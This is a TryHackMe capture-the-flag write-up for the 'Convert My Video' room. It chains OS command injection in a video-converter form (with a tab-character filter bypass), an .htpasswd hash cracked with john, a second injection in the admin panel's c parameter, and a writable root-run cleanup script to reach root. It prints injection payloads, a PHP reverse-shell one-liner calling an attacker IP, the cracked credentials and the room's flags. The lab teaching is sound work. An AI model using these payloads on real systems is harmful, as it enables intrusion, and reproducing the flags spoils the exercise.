# TryHackMe — Convert My Video

> A custom "YouTube to MP3" converter app passes user input straight into a shell call. Chained OS command injection, a cracked HTTP Basic Auth password, a second injection point hidden behind the admin panel, and a writable cleanup script lead all the way to root.

![Difficulty](https://img.shields.io/badge/Difficulty-Medium-orange)
![Focus](https://img.shields.io/badge/Focus-Privilege%20Escalation%20%7c%20OS%20Command%20Injection%20%7c%20Filter%20Bypass-blue?style=flat-square)
![Status](https://img.shields.io/badge/Status-Completed-success?style=flat-square)

---

## 🗺️ Attack Path Summary

```
Nmap scan (22, 80)
        │
        ▼
"Convert My Video" app → gobuster → /admin (401), /tmp/
        │
        ▼
yt_url parameter → ;;;  → shell syntax error reveals injection
        │
        ▼
;id;  → confirms RCE as www-data
        │
        ▼
Tab-based (%09) space-filter bypass → enumerate filesystem
        │
        ▼
;cd admin;cat .htpasswd;  → dump apr1 hash for "itsmeadmin"
        │
        ▼
john + rockyou.txt → password "jessie"
        │
        ▼
Login to /admin → observe "Clean Downloads" → second injection via ?c=
        │
        ▼
Inject PHP reverse-shell one-liner via c= → shell as www-data
        │
        ▼
cat admin/flag.txt → FLAG
        │
        ▼
/var/www/html/tmp writable → plant malicious clean.sh
        │
        ▼
Root-owned cleanup job executes it → root shell
        │
        ▼
cat /root/root.txt → ROOT FLAG
```

---

## 1. Reconnaissance — Nmap Scan

```bash
nmap -sV -sC 10.48.173.232
```

<img width="806" height="323" alt="1" src="https://github.com/user-attachments/assets/66b64c8c-b689-4fe6-b677-fb646bec9787" />

**Results:**

|  Port  | Service |              Version            |
|--------|---------|---------------------------------|
| 22/tcp |   ssh   | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 |
| 80/tcp |   http  |  Apache httpd 2.4.29 (Ubuntu)   |

---

## 2. The Web App

<img width="634" height="430" alt="2" src="https://github.com/user-attachments/assets/a62acc59-b966-48f6-8c04-f3474b0b054a" />

A custom front-end: a "Video ID" field and a **Convert!** button — presumably a `youtube-dl`-style backend that downloads a video and converts it to MP3.

### Directory discovery

```bash
gobuster dir -u http://10.48.173.232/ -w /usr/share/wordlists/dirb/big.txt
```

<img width="769" height="418" alt="3-1" src="https://github.com/user-attachments/assets/ebea3c92-2c5d-4ff4-9cd0-7940386865a3" />

### `/admin` — Basic Auth prompt

<img width="659" height="423" alt="3-2" src="https://github.com/user-attachments/assets/13c2eb5c-97a4-4462-b586-346cd5265da1" />

No credentials yet — moving on to the main app's input field first.

---

## 3. Discovering OS Command Injection

Intercepted the conversion request in Burp Suite and began fuzzing the `yt_url` parameter.

### Breaking the syntax

```
POST /
yt_url=%3b%3b%3b        (;;;)
```

<img width="908" height="328" alt="4" src="https://github.com/user-attachments/assets/500edb95-89e5-47d4-a0e1-50e0f050d6f5" />

```json
{"status":2,"errors":"sh: 1: Syntax error: \";;\" unexpected\n", ...}
```

The error (`sh: 1: Syntax error`) confirms the backend passes `yt_url` **directly into a shell command** with no sanitization.

### Confirming command execution

```
yt_url=%3bid%3b          (;id;)
```

<img width="914" height="396" alt="5" src="https://github.com/user-attachments/assets/99a378c8-291b-4bc6-81d8-7bb36d7c2172" />

```json
"output":"uid=33(www-data) gid=33(www-data) groups=33(www-data)\n"
```

🎯 **Command injection confirmed**, executing as `www-data`.

---

## 4. Enumerating the Filesystem Through the Injection

Spaces appeared to be filtered, so **tabs (`%09`)** were used in their place to bypass the filter.

```
yt_url=;ls\t-la;
```

<img width="1249" height="457" alt="6" src="https://github.com/user-attachments/assets/5d2049c2-9180-474d-9898-b6ddca8ec8ad" />

### Looking inside `/admin`

```
yt_url=;cd\tadmin;ls\t-la;
```

<img width="1212" height="443" alt="7" src="https://github.com/user-attachments/assets/0f54fa2a-e4e8-4385-929d-71af94f37c65" />

A `.htpasswd` file — exactly what gates the `/admin` Basic Auth prompt found earlier.

### Dumping the credentials

```
yt_url=;cd\tadmin;ls\t-a;cat\t.htpasswd;
```

<img width="913" height="348" alt="8" src="https://github.com/user-attachments/assets/fa9de656-0c5f-4446-9b54-2b249df4d691" />

```
itsmeadmin:$apr1$tbcm2uwv$UP1ylvgp4.zLKxWj8mc6y/
```

An **Apache `apr1` MD5-crypt hash** for the user `itsmeadmin`.

---

## 5. Cracking the Hash

```bash
echo '$apr1$tbcm2uwv$UP1ylvgp4.zLKxWj8mc6y/' > hash
john --wordlist=/usr/share/wordlists/rockyou.txt hash
```

<img width="764" height="267" alt="9" src="https://github.com/user-attachments/assets/e7a4fbc7-3a2a-48fc-a727-0240ecd67151" />

🔑 **Cracked credentials:** `itsmeadmin : jessie`

---

## 6. Logging Into the Admin Panel

<img width="500" height="265" alt="10" src="https://github.com/user-attachments/assets/3cd78dd4-d2cc-4407-aec6-50b766d5d515" />

Access granted to the admin panel.

### A second injection point: "Clean Downloads"

The admin panel has a **Clean Downloads** button. Watching it fire in Burp's HTTP history shows it sends:

<img width="1254" height="325" alt="11" src="https://github.com/user-attachments/assets/cde5b41a-2c77-4adf-80b5-10fec69d0740" />

```
GET /admin/?c=rm%20-rf%20/var/www/html/tmp/downloads
```

The `c` parameter is clearly **passed straight to a shell** on the backend as well — a second, authenticated command injection vector, this time easier to control directly (no filtering observed on this endpoint).

---

## 7. Getting a Shell via the Admin Panel

Crafted a PHP one-liner reverse shell and passed it through the `c` parameter (with Basic Auth credentials attached):

```php
php -r '$sock=fsockopen("192.168.137.77",4444);shell_exec("bash <&3 >&3 2>&3");'
```

<img width="1264" height="521" alt="12-1" src="https://github.com/user-attachments/assets/7e9e448e-a3e8-407a-83a4-58de0ae12928" />

### Catching the shell

<img width="563" height="137" alt="12-2" src="https://github.com/user-attachments/assets/96b0088c-63a4-47b0-a540-fedc66a2f8a8" />

```
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

---

## 8. Capturing the Flag

<img width="424" height="107" alt="13" src="https://github.com/user-attachments/assets/72cdae02-df60-45ee-84f6-9c2a42d08586" />

🚩 **Flag:** `flag{0d8486a0c0c42503bb60ac77f4046ed7}`

---

## 9. Privilege Escalation — Writable Cleanup Script

The `/var/www/html/tmp` directory (used by the "Clean Downloads" feature) is **writable by `www-data`**. Planted a malicious `clean.sh` script containing a reverse shell:

<img width="806" height="124" alt="14-1" src="https://github.com/user-attachments/assets/892314dc-5584-41b3-acde-e1e63a8625a9" />

A privileged process (a root-owned scheduled cleanup job) picks up and executes this script automatically. Catching the resulting connection:

```bash
nc -lnvp 5555
```

<img width="646" height="175" alt="14-2" src="https://github.com/user-attachments/assets/c9641817-411f-4cba-9951-716affec7178" />


Root access achieved.

---

## 10. Capturing the Root Flag

<img width="343" height="132" alt="15" src="https://github.com/user-attachments/assets/8f19a2b6-23e8-45d6-8bb1-4c05436507d8" />

🚩 **Root flag:** `flag{0d9b368018e912b541a4eb68399c5e94a}`

---


